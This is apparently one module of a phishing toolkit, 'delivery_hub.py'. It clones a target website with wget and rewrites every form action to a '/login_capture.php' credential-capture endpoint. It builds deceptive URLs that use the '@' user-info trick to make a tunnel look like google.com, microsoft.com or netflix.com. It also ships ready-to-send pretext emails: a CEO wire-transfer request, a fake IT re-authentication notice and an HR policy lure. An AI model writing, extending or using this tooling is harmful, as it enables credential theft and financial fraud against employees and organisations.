# modules/delivery_hub.py
import os
import subprocess
import re
import shutil
import requests
from modules.logger import log_to_report
from modules.cookie_auditor import run_cookie_auditor
from modules.hash_auditor import run_hash_auditor
from modules.email_analyzer import run_email_analyzer
from modules.antibot_shield import run_antibot_shield

# Pre-baked enterprise pretext templates mapping
PRETEXT_TEMPLATES = {
    "1": {
        "name": "🚨 Urgent Financial Request (CEO Wire)",
        "subject": "[URGENT] Immediate Remittance Authorization Required - Q3 Vendor Invoice",
        "body": (
            "Hi Team,\n\n"
            "I am currently tied up in an executive board briefing, but I noticed our account settlement\n"
            "with our critical vendor is still flagged as outstanding. This needs to be cleared out before\n"
            "close of business today to prevent a service interruption.\n\n"
            "Please log in to the enterprise billing vault below and authorize the immediate remittance of the funds:\n"
            "👉 {LINK_PLACEHOLDER}\n\n"
            "Send me the transaction reference number as soon as it's signed off.\n\n"
            "Thanks,\n"
            "Office of the Chief Executive Officer"
        )
    },
    "2": {
        "name": "🔐 Account Verification (IT Security SSO Migration)",
        "subject": "[CRITICAL] Immediate Action Required: Re-authenticate Corporate Identity",
        "body": (
            "Attention Team Member,\n\n"
            "Our internal security gateway detected an unauthorized access attempt on your corporate\n"
            "session profile. To prevent an automatic account lockdown, you are required to complete\n"
            "Multi-Factor identity validation immediately.\n\n"
            "Please secure your endpoint using the official IT portal below:\n"
            "👉 {LINK_PLACEHOLDER}\n\n"
            "Failure to authenticate within 2 hours will result in a suspension of active corporate network tokens.\n\n"
            "Sincerely,\n"
            "Global IT Infrastructure Security Desk"
        )
    },
    "3": {
        "name": "📈 HR Compliance Update (Mandatory Policy Review)",
        "subject": "ACTION REQUIRED: Review and Sign Updated Employee Handbook and Q4 Compensation Structure",
        "body": (
            "Dear Employee,\n\n"
            "As part of our annual corporate alignment strategy, HR operations has finalized the updated\n"
            "Employee Handbook and Q4 performance/compensation guidelines. All staff members are mandated\n"
            "to review and digitally sign the acknowledgement files within 24 hours.\n\n"
            "Please access the internal payroll and compliance portal to review your documentation:\n"
            "👉 {LINK_PLACEHOLDER}\n\n"
            "Thank you for your prompt attention to this matter.\n\n"
            "Regards,\n"
            "Department of Human Resources"
        )
    }
}

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def execute_cloner(target_url):
    """Handles identical background website mirroring using native tools."""
    if not target_url:
        return None
    if not target_url.startswith("http://") and not target_url.startswith("https://"):
        target_url = "https://" + target_url

    storage_dir = "cloned_web_assets"
    if not os.path.exists(storage_dir):
        os.makedirs(storage_dir)

    print(f"\033[94m[*] Mirroring site components for target source: {target_url}...\033[0m")
    clone_cmd = ["wget", "--no-check-certificate", "-E", "-k", "-p", "-P", storage_dir, target_url]

    try:
        subprocess.run(clone_cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=20)
        index_path = None
        for root, _, files in os.walk(storage_dir):
            for file in files:
                if file.endswith(".html") or file.endswith(".htm"):
                    index_path = os.path.join(root, file)
                    break
            if index_path:
                break

        if index_path:
            with open(index_path, "r", encoding="utf-8", errors="ignore") as f:
                content = f.read()
            # Intercept hook redirection swap
            modified = re.sub(r'action=["\'][^"\']*["\']', 'action="/login_capture.php"', content, flags=re.IGNORECASE)
            with open(index_path, "w", encoding="utf-8") as f:
                f.write(modified)
            print(f"\033[92m[+] Site mirror ready at: {index_path}\033[0m")
            return index_path
    except Exception as e:
        print(f"\033[91m[-] Mirroring interrupted: {str(e)[:40]}\033[0m")
    return None

def execute_masker(raw_tunnel):
    """Structures multi-layer obfuscated link arrays using user-info tags."""
    print("\nSelect Authority Domain Masking Template:")
    print(" google.com")
    print(" microsoft.com")
    print(" netflix.com")
    choice = input("\n\033[96m{Mãἅ⊰}\033[0m mask-choice> ").strip()
    
    # REMOVED TRAILING SLASHES SO THE USER-INFO BLOCK FORMATS CORRECTLY
    mask_base = "https://google.com"
    if choice == "2":
        mask_base = "https://microsoft.com"
    elif choice == "3":
        mask_base = "https://netflix.com"

    pretext_tag = input("Enter url social text modifier tag (e.g., secure-login): ").strip()
    if pretext_tag.startswith("-"):
        pretext_tag = pretext_tag.lstrip("-")

    # Add the joining dash divider natively
    if pretext_tag:
        mask_base = f"{mask_base}-{pretext_tag}"

    clean_tunnel = raw_tunnel.replace("https://", "").replace("http://", "")
    
    # Compiles cleanly as: https://google.com-secure-login@tunnel.com
    return f"{mask_base}@{clean_tunnel}"

def run_delivery_hub_menu(session_context):
    """The master interactive dashboard framework controller."""
    active_clone = "NOT GENERATED"
    active_tunnel = "NOT INITIALIZED"
    active_masked_link = "NOT GENERATED"

    while True:
        clear()
        print("\033[95m┌────────────────────────────────────────┐\033[0m")
        print("\033[95m│    🎣 ADVANCED DEPLOYMENT & DELIVERY    │\033[0m")
        print("\033[95m└────────────────────────────────────────┘\033[0m")
        print(f"  Target Active Domain: \033[93m{session_context['target_domain'] or 'NONE'}\033[0m")
        print(f"  Clone Layer State   : \033[96m{active_clone}\033[0m")
        print(f"  Tunnel Bridge Link  : \033[96m{active_tunnel}\033[0m")
        print(f"  Masked Deployment URL: \033[92m{active_masked_link}\033[0m\n")

        print(" Generate Identical Website Clone (Mirror Engine)")
        print(" Establish Public Tunnel Endpoint (Cloudflare Hook)")
        print(" Compile Masked Obfuscation Link Vector")
        print(" Construct Pretext Scenario Template Matrix")
        print(" Audit Target Cookie Security Attributes")
        print(" Verify Cryptographic Hash Strength Matrix")
        print(" Passive Domain Email Scraper & Analyzer")
        print(" Configure Anti-Bot Smart-Routing Shield")
        print(" Return back to Primary Framework Hub Menu")

        choice = input("\n\033[96m{Mãἅ⊰}\033[0m osint(delivery-hub)> ").strip()

        if choice == "1":
            target = session_context['target_domain']
            if not target:
                target = input("\nEnter target web URL to copy (e.g., target.com): ").strip()
            path = execute_cloner(target)
            if path:
                active_clone = f"ACTIVE ({os.path.basename(path)})"
            input("\nPress Enter to continue...")

        elif choice == "2":
            tunnel_url = input("\nEnter active tunnel endpoint address assigned to host: ").strip()
            if tunnel_url:
                active_tunnel = tunnel_url
                print("\033[92m[+] Tunnel endpoint recorded successfully into deployment cache.\033[0m")
            input("\nPress Enter to continue...")

        elif choice == "3":
            if active_tunnel == "NOT INITIALIZED":
                print("\033[91m[!] Error: Tunnel endpoint must be registered before link masking configurations.\033[0m")
            else:
                active_masked_link = execute_masker(active_tunnel)
                print(f"\n\033[92m[+] Compiled Link Vector: {active_masked_link}\033[0m")
            input("\nPress Enter to continue...")

        elif choice == "4":
            clear()
            print("\033[95m┌────────────────────────────────────────┐\033[0m")
            print("\033[95m│         🎭 PRETEXT TEMPLATE SELECTOR   │\033[0m")
            print("\033[95m└────────────────────────────────────────┘\033[0m")
            for k, v in PRETEXT_TEMPLATES.items():
                print(f" [{k}] {v['name']}")
            
            t_choice = input("\nSelect pretext narrative scenario layout: ").strip()
            if t_choice in PRETEXT_TEMPLATES:
                selected = PRETEXT_TEMPLATES[t_choice]
                link_to_use = active_masked_link if active_masked_link != "NOT GENERATED" else "http://[YOUR_TUNNEL_OR_MASKED_LINK]"
                compiled_body = selected["body"].format(LINK_PLACEHOLDER=link_to_use)
                
                clear()
                print("\033[92m┌────────────────────────────────────────────────────────────────────────┐\033[0m")
                print(f"📬 COMPILED SIMULATION EMAIL HEADERS & PAYLOAD BLOCK                    │\033[0m")
                print("\033[92m└────────────────────────────────────────────────────────────────────────┘\033[0m")
                print(f"\033[93mSUBJECT:\033[0m {selected['subject']}\033[0m")
                print("\033[94m─" * 74 + "\033[0m")
                print(compiled_body)
                print("\033[94m─" * 74 + "\033[0m")
                
                log_to_report("pretext_delivery", session_context.get('target_domain', 'unknown'), f"Generated scenario: {selected['name']}")
            else:
                print("\033[91m[-] Invalid template matrix allocation index selection.\033[0m")
